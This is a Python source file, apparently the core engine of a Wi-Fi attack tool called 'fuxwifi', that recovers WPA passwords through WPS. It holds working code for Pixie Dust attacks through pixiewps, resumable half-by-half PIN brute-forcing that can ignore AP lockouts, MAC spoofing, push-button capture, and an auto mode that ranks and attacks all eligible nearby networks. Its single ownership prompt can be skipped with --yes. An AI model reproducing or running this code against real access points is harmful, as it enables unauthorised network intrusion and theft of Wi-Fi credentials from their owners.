from __future__ import annotations

import shlex
import time
from contextlib import ExitStack, contextmanager
from dataclasses import dataclass
from typing import Any, Iterator

from ..config import RuntimeConfig
from ..console import Console
from ..environment import (
    AndroidInfo,
    AndroidWifiControl,
    Chipset,
    InterfaceInfo,
    MtkWifiControl,
    RootAccess,
    Runner,
    change_mac,
    detect_chipset,
    discover_interfaces,
    random_mac,
    rfkill_status,
    select_interface,
    unblock_wifi,
)
from ..models import AttackOutcome, CrackResult, Network, PinCandidate, SessionState
from ..storage import Database
from ..utils import normalize_bssid, utc_now
from . import pins
from .pixie import PixieResult, run_pixiewps
from .pins import suggested_candidates
from .routes import pixie_score, rank_networks
from .scanner import ScanError, scan_networks
from .supplicant import WpsState, WpsSupplicant


class EngineError(RuntimeError):
    pass


@dataclass
class PreparedDevice:
    interface: InterfaceInfo
    root: RootAccess
    wifi_control: AndroidWifiControl | None = None
    mtk_control: MtkWifiControl | None = None


class FuxEngine:
    def __init__(
        self,
        runner: Runner,
        db: Database,
        config: RuntimeConfig,
        console: Console,
        *,
        android: AndroidInfo | None = None,
    ) -> None:
        self.runner = runner
        self.db = db
        self.config = config
        self.console = console
        self.android = android or AndroidInfo.from_runner(runner)
        self.chipset: Chipset = detect_chipset(self.android)

    def resolve_interface(self, preferred: str | None = None) -> InterfaceInfo:
        interfaces = discover_interfaces(self.runner)
        try:
            iface = select_interface(interfaces, preferred or self.config.interface)
        except ValueError as exc:
            raise EngineError(str(exc)) from exc
        if iface is None:
            raise EngineError(
                "No wireless interface found. Make sure root works and Wi-Fi is not hard-blocked."
            )
        return iface

    @contextmanager
    def prepared_device(
        self,
        interface: InterfaceInfo,
        *,
        toggle: bool | None = None,
        mtk: bool | None = None,
        iface_down: bool | None = None,
        mac_changer: bool | None = None,
    ) -> Iterator[PreparedDevice]:
        root = self.runner.detect_root()
        if not root.available:
            raise EngineError(root.detail)
        effective_toggle = self.config.wifi_toggle if toggle is None else toggle
        effective_mtk = self.config.mtk_wifi if mtk is None else mtk
        effective_iface_down = self.config.iface_down if iface_down is None else iface_down
        effective_mac = self.config.mac_changer if mac_changer is None else mac_changer

        stack = ExitStack()
        wifi_control: AndroidWifiControl | None = None
        mtk_control: MtkWifiControl | None = None
        try:
            if self.android.is_android and effective_toggle:
                wifi_control = AndroidWifiControl(self.runner, log=lambda msg: self.console.info(msg))
                if not wifi_control.disable():
                    raise EngineError(
                        "Could not turn off Android Wi-Fi automatically. Turn Wi-Fi off in "
                        "Quick Settings and rerun with --no-wifi-toggle."
                    )
                stack.callback(wifi_control.restore)

            if effective_mtk:
                mtk_control = MtkWifiControl(self.runner, log=lambda msg: self.console.info(msg))
                mtk_control.activate()
                stack.callback(mtk_control.deactivate)

            if self.config.handle_rfkill:
                status = rfkill_status(self.runner)
                if status["hard"] > 0:
                    raise EngineError("Wi-Fi is hard-blocked by rfkill; enable Wi-Fi from the device switch.")
                if status["soft"] > 0:
                    self.console.info("Unblocking Wi-Fi with rfkill")
                    result = unblock_wifi(self.runner)
                    if not result.ok:
                        self.console.warn("rfkill unblock failed: " + (result.text or "unknown error"))

            ip = self.runner.which("ip")
            if ip:
                result = self.runner.run_root([ip, "link", "set", "dev", interface.name, "up"], timeout=8)
                self.console.debug("ip link up: " + (result.text or "ok"), self.config.verbose)

            if effective_mac:
                new_mac = random_mac(keep_vendor=self.config.keep_vendor_mac, current=interface.mac)
                ok, detail = change_mac(self.runner, interface.name, new_mac, root=root)
                if ok:
                    self.console.info(detail)
                else:
                    self.console.warn("MAC change skipped: " + detail)

            yield PreparedDevice(
                interface=interface,
                root=root,
                wifi_control=wifi_control,
                mtk_control=mtk_control,
            )
        finally:
            stack.close()
            if effective_iface_down:
                ip = self.runner.which("ip")
                if ip:
                    self.runner.run_root([ip, "link", "set", "dev", interface.name, "down"], timeout=8)

    @contextmanager
    def open_supplicant(self, prepared: PreparedDevice) -> Iterator[WpsSupplicant]:
        try:
            session = WpsSupplicant(
                self.runner,
                prepared.interface.name,
                root=prepared.root,
                verbose=self.config.verbose,
            )
        except Exception as exc:
            raise EngineError(str(exc)) from exc
        try:
            yield session
        finally:
            session.cleanup()

    # ------------------------------------------------------------------ scan

    def scan(
        self,
        interface: str | None = None,
        *,
        trigger: bool = True,
        timeout: float | None = None,
        toggle_on_busy: bool = True,
        save: bool = True,
    ) -> list[Network]:
        iface = self.resolve_interface(interface)
        scan_timeout = timeout or self.config.timeout
        try:
            networks = scan_networks(self.runner, iface.name, trigger=trigger, timeout=scan_timeout)
        except ScanError as first_error:
            root = self.runner.detect_root()
            can_retry = (
                toggle_on_busy
                and self.android.is_android
                and self.config.wifi_toggle
                and root.available
            )
            if not can_retry:
                raise EngineError(str(first_error)) from first_error
            self.console.info("System Wi-Fi is holding the interface; temporarily toggling it for the scan")
            try:
                with self.prepared_device(iface, mac_changer=False):
                    networks = scan_networks(self.runner, iface.name, trigger=trigger, timeout=scan_timeout)
            except (ScanError, EngineError) as second_error:
                raise EngineError(str(second_error)) from second_error
        if save:
            count = self.db.save_scan(networks)
            self.db.record_event("info", f"Scanned {count} networks on {iface.name}")
        return networks

    # ------------------------------------------------------------- helpers

    def _fallback_ssid(self, bssid: str) -> str:
        network = self.db.get_target_network(bssid)
        return network.ssid if network else ""

    def _existing_result(self, bssid: str, pin: str, psk: str, method: str) -> CrackResult | None:
        for result in self.db.get_results(bssid):
            if result.pin == pin and result.psk == psk and result.method == method:
                return result
        return None

    def _store_success(
        self,
        bssid: str,
        ssid: str,
        pin: str,
        psk: str,
        method: str,
        notes: str = "",
    ) -> tuple[CrackResult, bool]:
        existing = self._existing_result(bssid, pin, psk, method)
        if existing is not None:
            return existing, False
        result = CrackResult(
            bssid=bssid,
            ssid=ssid or self._fallback_ssid(bssid),
            pin=pin,
            psk=psk,
            method=method,
            created_at=utc_now(),
            verified=True,
            notes=notes,
        )
        if self.config.save_results:
            result.id = self.db.save_result(result)
            self.db.record_event(
                "success",
                f"Credential recovered via {method}",
                bssid=bssid,
            )
            for kind in ("pixie", "bruteforce"):
                session = self.db.get_session(kind, bssid)
                if session and session.status != "done":
                    session.status = "done"
                    session.state["result"] = "GOT_PSK"
                    self.db.save_session(session)
        self.console.success(f"Cracked {result.ssid or '<hidden SSID>'} ({bssid})")
        self.console.write("    PIN: " + (pin or "<empty>"))
        self.console.write("    PSK: " + psk)
        self.console.write("    Method: " + method)
        return result, True

    def _state_to_outcome(
        self,
        state: WpsState,
        bssid: str,
        pin: str,
        *,
        attempts: int,
    ) -> AttackOutcome:
        return AttackOutcome(
            status=state.status or "WPS_FAIL",
            bssid=bssid,
            pin=pin,
            psk=state.psk,
            essid=state.essid,
            last_message=state.last_message,
            first_half_valid=state.first_half_valid,
            message=state.detail,
            timed_out=state.timed_out,
            locked=state.lock_detected,
            attempts=attempts,
        )

    def _attempt_pin(
        self,
        supplicant: WpsSupplicant,
        bssid: str,
        pin: str,
        *,
        timeout: float,
        method: str,
        attempts: int = 1,
    ) -> tuple[AttackOutcome, WpsState]:
        def on_event(event: str) -> None:
            self.console.debug(event, self.config.verbose)

        state = supplicant.exchange_pin(bssid, pin, timeout=timeout, on_event=on_event)
        outcome = self._state_to_outcome(state, bssid, pin, attempts=attempts)
        if outcome.success:
            self._store_success(
                bssid,
                state.essid or self._fallback_ssid(bssid),
                pin,
                state.psk,
                method,
            )
        return outcome, state

    # --------------------------------------------------------------- pixie

    def pixie(
        self,
        bssid: str,
        *,
        interface: str | None = None,
        initial_pin: str | None = None,
        default_pins: bool = False,
        force: bool = False,
        show_cmd: bool = False,
        resume: bool = True,
        timeout: float | None = None,
        persist_session: bool = True,
    ) -> AttackOutcome:
        target = normalize_bssid(bssid)
        iface = self.resolve_interface(interface)
        with self.prepared_device(iface) as prepared:
            with self.open_supplicant(prepared) as supplicant:
                return self._pixie_attack(
                    supplicant,
                    target,
                    interface_name=iface.name,
                    initial_pin=initial_pin,
                    default_pins=default_pins,
                    force=force,
                    show_cmd=show_cmd,
                    resume=resume,
                    timeout=timeout,
                    persist_session=persist_session,
                )

    def _pixie_candidates(
        self,
        bssid: str,
        *,
        initial_pin: str | None,
        default_pins: bool,
        resume: bool,
    ) -> list[PinCandidate]:
        candidates: list[PinCandidate] = []
        if resume:
            saved = self.db.get_session("pixie", bssid)
            if saved and saved.status == "pending":
                saved_pin = saved.state.get("pin")
                if isinstance(saved_pin, str):
                    candidates.append(
                        PinCandidate(saved_pin, "Saved Pixie PIN", "pixie-resume", "session")
                    )
        if initial_pin is not None:
            candidates.insert(
                0,
                PinCandidate(
                    pins.parse_pin(initial_pin),
                    "User PIN",
                    "user",
                    "user",
                ),
            )
        if default_pins:
            candidates.extend(pins.all_candidates(bssid, include_empty=False, include_static=True))
        if not candidates:
            hint_candidates = suggested_candidates(bssid)
            candidates.extend(hint_candidates[:2])
            common_pin = pins.generate_pin("pinCisco", bssid)
            if all(c.pin != common_pin for c in candidates):
                candidates.append(
                    PinCandidate(common_pin, "Common default PIN", "common", "common")
                )
        return pins.dedupe_candidates(candidates)

    def _pixie_attack(
        self,
        supplicant: WpsSupplicant,
        bssid: str,
        *,
        interface_name: str,
        initial_pin: str | None = None,
        default_pins: bool = False,
        force: bool = False,
        show_cmd: bool = False,
        resume: bool = True,
        timeout: float | None = None,
        persist_session: bool = True,
    ) -> AttackOutcome:
        attempt_timeout = timeout or self.config.timeout
        network = self.db.get_target_network(bssid)
        if network and network.wps_locked is True:
            self.console.warn(
                "Scan history marks this AP as WPS-locked; a Pixie attempt can still collect M1/M2."
            )
        candidates = self._pixie_candidates(
            bssid,
            initial_pin=initial_pin,
            default_pins=default_pins,
            resume=resume,
        )
        last_outcome: AttackOutcome | None = None
        tried: set[str] = set()
        pixie_attempted = False
        pixie_data = None
        total_attempts = 0

        for index, candidate in enumerate(candidates):
            if candidate.pin in tried:
                continue
            tried.add(candidate.pin)
            total_attempts += 1
            self.console.step(
                f"Trying {candidate.name} PIN {candidate.pin or '<empty>'} (attempt {total_attempts})"
            )
            outcome, state = self._attempt_pin(
                supplicant,
                bssid,
                candidate.pin,
                timeout=attempt_timeout,
                method="pixiewps" if candidate.algorithm == "pixie-resume" else "default-pin",
                attempts=total_attempts,
            )
            outcome.attempts = total_attempts
            last_outcome = outcome
            if outcome.success:
                return outcome
            if outcome.locked:
                self.console.warn(
                    "AP reports WPS setup locked"
                    + (f" ({outcome.message})" if outcome.message else "")
                )

            if state.pixie.complete() and not pixie_attempted:
                pixie_attempted = True
                pixie_data = state.pixie
                remaining = index + 1 < len(candidates) and default_pins
                result = self._run_pixie_solver(
                    pixie_data,
                    force=force,
                    show_cmd=show_cmd,
                )
                if result.pin is not None:
                    pin = result.pin
                    self.console.success(f"Pixiewps recovered PIN: {pin or '<empty>'}")
                    self.console.step("Verifying recovered PIN with the AP")
                    total_attempts += 1
                    final_outcome, final_state = self._attempt_pin(
                        supplicant,
                        bssid,
                        pin,
                        timeout=attempt_timeout,
                        method="pixiewps",
                        attempts=total_attempts,
                    )
                    final_outcome.attempts = total_attempts
                    last_outcome = final_outcome
                    if final_outcome.success:
                        return final_outcome
                    final_outcome.message = (
                        f"Pixiewps recovered PIN {pin or '<empty>'} but verification failed: "
                        + (final_outcome.message or "AP rejected the PIN")
                    )
                    if persist_session:
                        self._save_pixie_pending(
                            bssid,
                            interface_name,
                            pin,
                            total_attempts,
                            final_outcome.message,
                            result.psk,
                        )
                    return final_outcome

                self.console.warn("Pixiewps did not recover a PIN: " + (result.error or "no PIN found"))
                if not remaining:
                    break
                self.console.info("Trying the remaining generated default PINs")
                continue

            if not pixie_data and not default_pins:
                # Keep trying a few hinted PINs only if this attempt produced no M1/M2 data.
                continue
            if outcome.locked:
                break

        if last_outcome is None:
            last_outcome = AttackOutcome(
                status="WPS_FAIL",
                bssid=bssid,
                message="No PIN candidates were available",
                attempts=total_attempts,
            )
        elif not last_outcome.message:
            last_outcome.message = "WPS exchange ended without recovering a credential"
        if last_outcome.attempts == 1 and total_attempts > 1:
            last_outcome.attempts = total_attempts
        if pixie_data and not pixie_data.complete():
            last_outcome.message = (
                (last_outcome.message + "; ") if last_outcome.message else ""
            ) + "not enough Pixie data was captured"
        elif not pixie_data:
            last_outcome.message = (
                (last_outcome.message + "; ") if last_outcome.message else ""
            ) + "no M1/M2 Pixie data was captured (WPS may be locked or unsupported)"
        return last_outcome

    def _run_pixie_solver(self, data: Any, *, force: bool, show_cmd: bool) -> PixieResult:
        binary = self.runner.which("pixiewps") or "pixiewps"
        try:
            command = data.command(binary, force=force)
        except ValueError as exc:
            return PixieResult(returncode=2, error=str(exc))
        if show_cmd or self.config.verbose:
            self.console.info("pixiewps command: " + shlex.join(command))
        self.console.step("Running offline Pixie Dust solver")
        return run_pixiewps(self.runner, data, binary=self.runner.which("pixiewps"), force=force)

    def _save_pixie_pending(
        self,
        bssid: str,
        interface_name: str,
        pin: str,
        attempts: int,
        reason: str,
        psk_hint: str = "",
    ) -> None:
        if not self.config.save_results:
            return
        existing = self.db.get_session("pixie", bssid)
        self.db.save_session(
            SessionState(
                kind="pixie",
                bssid=bssid,
                interface=interface_name,
                status="pending",
                attempts=attempts,
                created_at=existing.created_at if existing else "",
                state={
                    "pin": pin,
                    "reason": reason,
                    "pixie_psk_hint": psk_hint,
                    "updated": utc_now(),
                },
            )
        )

    # ---------------------------------------------------------- bruteforce

    def bruteforce(
        self,
        bssid: str,
        *,
        interface: str | None = None,
        first_half: str | None = None,
        start_first: int = 0,
        start_second: int = 0,
        fresh: bool = False,
        timeout: float | None = None,
        probe_timeout: float | None = None,
        delay: float | None = None,
        lock_delay: float | None = None,
        fail_wait: float | None = None,
        ignore_locks: bool = False,
        max_attempts: int | None = None,
        full_pin: str | None = None,
        mac_changer: bool | None = None,
    ) -> AttackOutcome:
        target = normalize_bssid(bssid)
        iface = self.resolve_interface(interface)
        if full_pin is not None and first_half is not None:
            raise EngineError("Use either --pin or --first-half, not both")
        with self.prepared_device(iface, mac_changer=mac_changer) as prepared:
            with self.open_supplicant(prepared) as supplicant:
                return self._bruteforce_attack(
                    supplicant,
                    target,
                    interface_name=iface.name,
                    first_half=first_half,
                    start_first=start_first,
                    start_second=start_second,
                    fresh=fresh,
                    timeout=timeout,
                    probe_timeout=probe_timeout,
                    delay=delay,
                    lock_delay=lock_delay,
                    fail_wait=fail_wait,
                    ignore_locks=ignore_locks,
                    max_attempts=max_attempts,
                    full_pin=full_pin,
                )

    def _bruteforce_attack(
        self,
        supplicant: WpsSupplicant,
        bssid: str,
        *,
        interface_name: str,
        first_half: str | None = None,
        start_first: int = 0,
        start_second: int = 0,
        fresh: bool = False,
        timeout: float | None = None,
        probe_timeout: float | None = None,
        delay: float | None = None,
        lock_delay: float | None = None,
        fail_wait: float | None = None,
        ignore_locks: bool = False,
        max_attempts: int | None = None,
        full_pin: str | None = None,
    ) -> AttackOutcome:
        attempt_timeout = timeout or self.config.timeout
        probe_limit = probe_timeout or min(self.config.timeout, self.config.m57_timeout)
        attempt_delay = self.config.delay if delay is None else delay
        lock_wait = self.config.lock_delay if lock_delay is None else lock_delay
        failure_wait = self.config.fail_wait if fail_wait is None else fail_wait
        attempt_cap = self.config.max_attempts if max_attempts is None else max_attempts

        if full_pin is not None:
            pin = pins.parse_pin(full_pin)
            self.console.step(f"Trying PIN {pin or '<empty>'}")
            outcome, _state = self._attempt_pin(
                supplicant,
                bssid,
                pin,
                timeout=attempt_timeout,
                method="pin",
            )
            return outcome

        existing = None if fresh else self.db.get_session("bruteforce", bssid)
        if existing is not None and existing.status == "done":
            return AttackOutcome(
                status="STOPPED",
                bssid=bssid,
                message="This brute-force session already finished; use --fresh to start again.",
            )
        if fresh and existing is not None:
            self.db.delete_session("bruteforce", bssid)
            existing = None

        if first_half is not None:
            first_half = pins.parse_first_half(first_half)
        if start_first < 0 or start_first > 9999:
            raise EngineError("--start-first must be between 0 and 9999")
        if start_second < 0 or start_second > 999:
            raise EngineError("--start-second must be between 0 and 999")

        if existing is not None:
            state = existing.state
            phase = str(state.get("phase", "first"))
            next_first = int(state.get("next_first", 0))
            saved_first = state.get("first_half") or ""
            next_second = int(state.get("next_second", 0))
            attempts = int(existing.attempts)
            created_at = existing.created_at
            self.console.info(
                f"Resuming brute-force session for {bssid}: {attempts} attempts already saved"
            )
            if first_half is not None:
                phase = "second"
                saved_first = first_half
                next_second = start_second
            elif saved_first and phase == "second":
                first_half = str(saved_first)
        else:
            attempts = 0
            created_at = utc_now()
            next_first = start_first
            next_second = start_second
            if first_half is not None:
                phase = "second"
            else:
                phase = "first"
                first_half = ""
            self.console.info(
                f"Starting brute-force session for {bssid}. Progress is saved every few attempts."
            )

        if phase == "second":
            if not first_half:
                phase = "first"
                next_first = max(next_first, start_first)
        else:
            saved_first = ""

        finished = False
        session_kind = "bruteforce"

        def save_session(status: str) -> None:
            if not self.config.save_results:
                return
            self.db.save_session(
                SessionState(
                    kind=session_kind,
                    bssid=bssid,
                    interface=interface_name,
                    status=status,
                    attempts=attempts,
                    created_at=created_at,
                    state={
                        "phase": phase,
                        "next_first": next_first,
                        "first_half": saved_first,
                        "next_second": next_second,
                        "started_at": created_at,
                        "last_pin": last_pin,
                    },
                )
            )

        last_pin = ""
        last_outcome: AttackOutcome | None = None
        run_attempts = 0
        run_started = time.monotonic()
        consecutive_failures = 0
        lock_hits = 0

        try:
            while True:
                if phase == "first" and next_first > 9999:
                    finished = True
                    save_session("exhausted")
                    return AttackOutcome(
                        status="STOPPED",
                        bssid=bssid,
                        message="All 10,000 first-half probes were tried without a valid PIN.",
                        attempts=attempts,
                    )
                if phase == "second" and next_second > 999:
                    saved_first = ""
                    first_half = ""
                    phase = "first"
                    next_first += 1
                    next_second = 0
                    save_session("active")
                    continue
                if attempt_cap and run_attempts >= attempt_cap:
                    save_session("active")
                    self.console.info(
                        f"Stopped after {run_attempts} attempts; session saved for resume"
                    )
                    return AttackOutcome(
                        status="STOPPED",
                        bssid=bssid,
                        message=(
                            f"Stopped after {run_attempts} attempts in this run. "
                            f"Resume with: fuxwifi bruteforce --bssid {bssid}"
                        ),
                        attempts=attempts,
                    )

                if phase == "first":
                    if next_first % 100 == 0 and next_first > 0 and last_outcome is not None:
                        elapsed = max(0.001, time.monotonic() - run_started)
                        rate = run_attempts / elapsed
                        self.console.info(
                            f"First half progress: {next_first}/10000 (run attempts {run_attempts}, {rate:.2f}/s)"
                        )
                    first = f"{next_first:04d}"
                    pin = pins.first_half_probe(first)
                    last_pin = pin
                    outcome, state = self._attempt_pin(
                        supplicant,
                        bssid,
                        pin,
                        timeout=probe_limit,
                        method="bruteforce",
                        attempts=attempts + 1,
                    )
                    attempts += 1
                    run_attempts += 1
                    outcome.attempts = attempts
                    last_outcome = outcome
                    if outcome.success:
                        finished = True
                        save_session("done")
                        return outcome
                    if outcome.locked and not ignore_locks:
                        lock_hits += 1
                        if lock_hits > 2:
                            finished = True
                            save_session("locked")
                            outcome.message = (
                                outcome.message
                                + "; AP lock persisted. Resume later with the same command."
                            )
                            return outcome
                        self.console.warn(
                            f"AP locked WPS; waiting {lock_wait:.0f}s before retrying {first}"
                        )
                        time.sleep(lock_wait)
                        continue
                    lock_hits = 0
                    if outcome.first_half_valid:
                        phase = "second"
                        saved_first = first
                        first_half = first
                        next_second = 0
                        consecutive_failures = 0
                        self.console.success(f"First half of the PIN found: {first}")
                        save_session("active")
                        continue
                    next_first += 1
                    if outcome.timed_out or outcome.status == "WPS_FAIL":
                        consecutive_failures += 1
                        if failure_wait > 0 and consecutive_failures % 10 == 0:
                            self.console.warn(
                                f"10 consecutive failures/timeouts; sleeping {failure_wait:.0f}s"
                            )
                            time.sleep(failure_wait)
                    else:
                        consecutive_failures = 0
                    if attempt_delay > 0:
                        time.sleep(attempt_delay)
                    if attempts % 5 == 0:
                        save_session("active")
                    continue

                # phase == "second"
                if not saved_first:
                    phase = "first"
                    continue
                if next_second > 0 and next_second % 100 == 0 and (next_second % 100 == 0) and last_pin:
                    # keep this branch cheap: no repeated progress spam within one boundary
                    pass
                pin = pins.second_half_pin(saved_first, next_second)
                last_pin = pin
                outcome, state = self._attempt_pin(
                    supplicant,
                    bssid,
                    pin,
                    timeout=attempt_timeout,
                    method="bruteforce",
                    attempts=attempts + 1,
                )
                attempts += 1
                run_attempts += 1
                outcome.attempts = attempts
                last_outcome = outcome
                if outcome.success:
                    finished = True
                    save_session("done")
                    return outcome
                if outcome.locked and not ignore_locks:
                    lock_hits += 1
                    if lock_hits > 2:
                        finished = True
                        save_session("locked")
                        outcome.message = (
                            outcome.message
                            + "; AP lock persisted. Resume later with the same command."
                        )
                        return outcome
                    self.console.warn(
                        f"AP locked WPS; waiting {lock_wait:.0f}s before retrying {pin}"
                    )
                    time.sleep(lock_wait)
                    continue
                lock_hits = 0
                next_second += 1
                if attempt_delay > 0:
                    time.sleep(attempt_delay)
                if next_second % 50 == 0:
                    self.console.info(
                        f"Second half progress: {next_second}/1000 for first half {saved_first}"
                    )
                if attempts % 5 == 0:
                    save_session("active")
        finally:
            if not finished:
                save_session("active")

    # ------------------------------------------------------------------ pbc

    def pbc(
        self,
        bssid: str | None = None,
        *,
        interface: str | None = None,
        timeout: float | None = None,
    ) -> AttackOutcome:
        target = normalize_bssid(bssid) if bssid else None
        iface = self.resolve_interface(interface)
        run_timeout = timeout or 120.0
        with self.prepared_device(iface) as prepared:
            with self.open_supplicant(prepared) as supplicant:
                self.console.info(
                    "Put the access point in WPS push-button mode now (press its WPS button)."
                )
                state = supplicant.exchange_pbc(
                    target,
                    timeout=run_timeout,
                    on_event=lambda event: self.console.debug(event, self.config.verbose),
                )
                outcome = self._state_to_outcome(
                    state,
                    target or state.bssid or "",
                    "",
                    attempts=1,
                )
                if outcome.success:
                    self._store_success(
                        outcome.bssid,
                        state.essid or self._fallback_ssid(outcome.bssid),
                        "",
                        state.psk,
                        "pbc",
                    )
                return outcome

    # ----------------------------------------------------------------- auto

    def auto(
        self,
        *,
        interface: str | None = None,
        signal: int | None = None,
        max_targets: int | None = None,
        dry_run: bool = False,
        reset: bool = False,
        timeout: float | None = None,
        pin_timeout: float | None = None,
    ) -> list[AttackOutcome]:
        iface = self.resolve_interface(interface)
        if reset:
            for session in self.db.list_sessions(kind="auto"):
                self.db.delete_session("auto", session.bssid)
            self.console.info("Cleared previous auto-audit history")
        networks = self.scan(iface.name, timeout=self.config.auto_timeout)
        threshold = self.config.auto_signal if signal is None else signal
        target_limit = self.config.auto_max_targets if max_targets is None else max_targets
        eligible: list[Network] = []
        for net in networks:
            if not net.wps or net.wps_locked is True:
                continue
            if net.signal_dbm is not None and net.signal_dbm < threshold:
                continue
            previous = self.db.get_session("auto", net.bssid)
            if previous is not None and previous.status == "done":
                continue
            eligible.append(net)
        eligible = rank_networks(eligible)
        if target_limit > 0:
            eligible = eligible[:target_limit]
        if not eligible:
            self.console.info("No eligible WPS targets were found for the auto audit")
            return []

        self.console.info(f"Auto audit plan: {len(eligible)} target(s), signal cutoff {threshold} dBm")
        for net in eligible:
            score, reason = pixie_score(net)
            self.console.write(
                f"    {net.bssid}  {net.ssid or '<hidden>':<24}  {net.signal_label:>9}  score {score:>3}  {reason}"
            )
        if dry_run:
            return []
        if not self.config.assume_yes and not self.console.confirm(
            "Start the auto audit? Only continue on networks you own or may test.",
            default=False,
        ):
            self.console.warn("Cancelled. Pass --yes for non-interactive runs.")
            return []

        auto_timeout = timeout or self.config.auto_timeout
        auto_pin_timeout = pin_timeout or self.config.auto_pin_timeout
        outcomes: list[AttackOutcome] = []
        with self.prepared_device(iface) as prepared:
            with self.open_supplicant(prepared) as supplicant:
                for net in eligible:
                    self.console.info(f"Auto target {net.bssid} {net.ssid or '<hidden>'}")
                    try:
                        outcome = self._pixie_attack(
                            supplicant,
                            net.bssid,
                            interface_name=iface.name,
                            default_pins=True,
                            resume=False,
                            timeout=auto_timeout,
                            persist_session=False,
                        )
                    except EngineError as exc:
                        outcome = AttackOutcome(
                            status="WPS_FAIL",
                            bssid=net.bssid,
                            essid=net.ssid,
                            message=str(exc),
                        )
                    outcomes.append(outcome)
                    previous = self.db.get_session("auto", net.bssid)
                    self._record_auto(net, iface.name, outcome, previous)
        return outcomes

    def _record_auto(
        self,
        net: Network,
        interface_name: str,
        outcome: AttackOutcome,
        previous: SessionState | None,
    ) -> None:
        if not self.config.save_results:
            return
        self.db.save_session(
            SessionState(
                kind="auto",
                bssid=net.bssid,
                interface=interface_name,
                status="done",
                attempts=outcome.attempts,
                created_at=previous.created_at if previous else "",
                state={
                    "ssid": net.ssid,
                    "result": outcome.status,
                    "success": outcome.success,
                    "message": outcome.message,
                    "updated": utc_now(),
                },
            )
        )
